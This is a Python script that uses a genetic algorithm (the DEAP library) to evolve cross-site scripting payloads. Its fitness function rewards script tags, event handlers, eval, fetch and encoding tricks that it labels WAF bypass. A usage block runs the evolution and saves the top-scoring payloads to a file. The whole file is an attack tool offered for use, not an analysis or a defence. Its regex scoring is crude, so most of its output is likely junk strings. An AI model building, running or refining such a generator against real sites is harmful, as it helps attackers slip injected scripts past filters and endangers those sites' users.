# evolutionary_payloads.py - Evolutionary algorithm for payload generation
import random
import re
import json
from deap import base, creator, tools, algorithms

class EvolutionaryXSSGenerator:
    def __init__(self):
        self.chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789<>/='\"()&%#;"
        self.fitness_cache = {}
        
        # Define fitness function
        creator.create("FitnessMax", base.Fitness, weights=(1.0,))
        creator.create("Individual", list, fitness=creator.FitnessMax)
        
        self.toolbox = base.Toolbox()
        self.toolbox.register("attr_char", random.choice, self.chars)
        self.toolbox.register("individual", tools.initRepeat, 
                             creator.Individual, self.toolbox.attr_char, n=30)
        self.toolbox.register("population", tools.initRepeat, list, 
                             self.toolbox.individual)
        self.toolbox.register("evaluate", self.evaluate_individual)
        self.toolbox.register("mate", tools.cxTwoPoint)
        self.toolbox.register("mutate", self.mutate_individual)
        self.toolbox.register("select", tools.selTournament, tournsize=3)
    
    def evaluate_individual(self, individual):
        """Evaluate fitness of an individual"""
        payload = ''.join(individual)
        
        # Check cache
        if payload in self.fitness_cache:
            return self.fitness_cache[payload]
        
        score = 0
        
        # 1. Must contain XSS indicators
        if re.search(r'alert|eval|fetch|on\w+=|<script', payload):
            score += 30
        
        # 2. WAF bypass indicators
        if '%' in payload:
            score += 10
        if '&#' in payload:
            score += 10
        if re.search(r'\\u[0-9a-fA-F]{4}', payload):
            score += 15
        
        # 3. Multiple evasion techniques
        techniques = 0
        if any(c in payload for c in '<>"\'='):
            techniques += 1
        if '//' in payload:
            techniques += 1
        if '/*' in payload:
            techniques += 1
        if any(c in payload for c in '();{}[]'):
            techniques += 1
        score += techniques * 5
        
        # 4. Length penalty (shorter is better)
        if len(payload) < 50:
            score += 20
        elif len(payload) < 100:
            score += 10
        
        # 5. JavaScript execution score
        if re.search(r'alert\s*\(', payload):
            score += 20
        if re.search(r'eval\s*\(', payload):
            score += 15
        if re.search(r'fetch\s*\(', payload):
            score += 15
        if re.search(r'window\.location', payload):
            score += 10
        
        # 6. HTML injection score
        if '<' in payload and '>' in payload:
            score += 15
        if '=' in payload:
            score += 5
        
        # Cache result
        self.fitness_cache[payload] = (score,)
        return (score,)
    
    def mutate_individual(self, individual):
        """Mutate individual with XSS-specific mutations"""
        if random.random() < 0.3:
            # Insert random characters
            pos = random.randint(0, len(individual)-1)
            individual[pos:pos] = [random.choice(self.chars)]
        
        if random.random() < 0.3:
            # Delete random characters
            if len(individual) > 10:
                pos = random.randint(0, len(individual)-1)
                del individual[pos]
        
        if random.random() < 0.3:
            # Replace characters
            pos = random.randint(0, len(individual)-1)
            individual[pos] = random.choice(self.chars)
        
        # Special XSS mutations
        if random.random() < 0.2:
            # Insert event handler
            events = ['onload', 'onerror', 'onclick', 'onmouseover', 'onfocus']
            pos = random.randint(0, len(individual)-10)
            event = random.choice(events)
            for i, c in enumerate(event):
                if pos + i < len(individual):
                    individual[pos + i] = c
        
        if random.random() < 0.2:
            # Insert script tag
            pos = random.randint(0, len(individual)-5)
            script = '<script>' + 'x' * random.randint(1, 10) + '</script>'
            for i, c in enumerate(script):
                if pos + i < len(individual):
                    individual[pos + i] = c
        
        return individual,
    
    def evolve_population(self, generations=20, population_size=50):
        """Evolve population to generate better payloads"""
        print('[Evolution] Starting evolutionary algorithm...')
        
        pop = self.toolbox.population(n=population_size)
        
        # Evaluate all individuals
        fitnesses = list(map(self.toolbox.evaluate, pop))
        for ind, fit in zip(pop, fitnesses):
            ind.fitness.values = fit
        
        print(f'[Evolution] Generation 0 - Best: {max(ind.fitness.values[0] for ind in pop)}')
        
        for gen in range(1, generations):
            # Select next generation
            offspring = self.toolbox.select(pop, len(pop))
            offspring = list(map(self.toolbox.clone, offspring))
            
            # Apply crossover and mutation
            for child1, child2 in zip(offspring[::2], offspring[1::2]):
                if random.random() < 0.5:
                    self.toolbox.mate(child1, child2)
                    del child1.fitness.values
                    del child2.fitness.values
            
            for mutant in offspring:
                if random.random() < 0.2:
                    self.toolbox.mutate(mutant)
                    del mutant.fitness.values
            
            # Evaluate new generation
            invalid_ind = [ind for ind in offspring if not ind.fitness.valid]
            fitnesses = map(self.toolbox.evaluate, invalid_ind)
            for ind, fit in zip(invalid_ind, fitnesses):
                ind.fitness.values = fit
            
            pop[:] = offspring
            
            # Report progress
            best = max(pop, key=lambda x: x.fitness.values[0])
            print(f'[Evolution] Generation {gen} - Best: {best.fitness.values[0]}')
        
        # Get best individuals
        best_individuals = sorted(pop, key=lambda x: x.fitness.values[0], reverse=True)[:10]
        best_payloads = [''.join(ind) for ind in best_individuals]
        
        print('[Evolution] Top 10 payloads:')
        for i, payload in enumerate(best_payloads, 1):
            print(f'{i}. {payload} (score: {best_individuals[i-1].fitness.values[0]})')
        
        return best_payloads

# Usage
evolution = EvolutionaryXSSGenerator()
best_payloads = evolution.evolve_population(generations=30, population_size=100)

# Save results
with open('evolutionary_payloads.txt', 'w') as f:
    for payload in best_payloads:
        f.write(payload + '\n')
